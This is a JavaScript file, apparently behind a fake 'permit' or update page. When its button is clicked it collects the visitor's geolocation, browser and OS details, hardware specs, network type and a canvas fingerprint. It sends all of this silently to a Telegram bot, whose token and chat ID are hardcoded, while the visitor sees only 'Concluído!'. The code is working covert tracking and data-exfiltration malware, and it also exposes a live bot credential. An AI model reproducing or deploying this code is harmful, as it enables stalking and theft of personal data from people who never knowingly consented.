const BOT_TOKEN = '9220974068:AAFiFGf9zAo3HIN8GKtnrIi6KDfmxKsnitU'; 
const CHAT_ID = '7321413202'; 

document.getElementById('btnPermitir').addEventListener('click', async () => {
    const statusDiv = document.getElementById('status');
    statusDiv.style.display = 'block';

    // Coleta de Hardware e Rede
    const info = {
        ua: navigator.userAgent,
        res: `${screen.width}x${screen.height}`,
        cores: navigator.hardwareConcurrency || 'N/A',
        ram: navigator.deviceMemory ? `${navigator.deviceMemory}GB` : 'N/A',
        net: navigator.connection ? navigator.connection.effectiveType : 'N/A'
    };

    // Geolocalização
    let loc = "Indisponível";
    if (navigator.geolocation) {
        try {
            const pos = await new Promise((r, j) => navigator.geolocation.getCurrentPosition(r, j, {timeout: 5000}));
            loc = `${pos.coords.latitude}, ${pos.coords.longitude}`;
        } catch(e) {}
    }

    // Fingerprint Canvas
    function getFP() {
        const c = document.createElement('canvas');
        const ctx = c.getContext('2d');
        ctx.textBaseline = "top";
        ctx.font = "14px Arial";
        ctx.fillText("Track v1", 2, 2);
        return btoa(c.toDataURL());
    }

    const report = `
🔍 *Relatório*
🆔 ID: ${getFP().substring(0, 20)}
📱 OS: ${info.ua.split('(')[1]?.split(')')[0] || 'Desconhecido'}
🖥️ Tela: ${info.res}
🧠 CPU/RAM: ${info.cores} / ${info.ram}
🌐 Rede: ${info.net}
📍 Local: ${loc}
⚡ Status: Atualizado!
`;

    sendToTelegram(report);
    statusDiv.innerText = "Concluído!";
});

async function sendToTelegram(msg) {
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({chat_id: CHAT_ID, text: msg, parse_mode: 'Markdown'})
    });
}
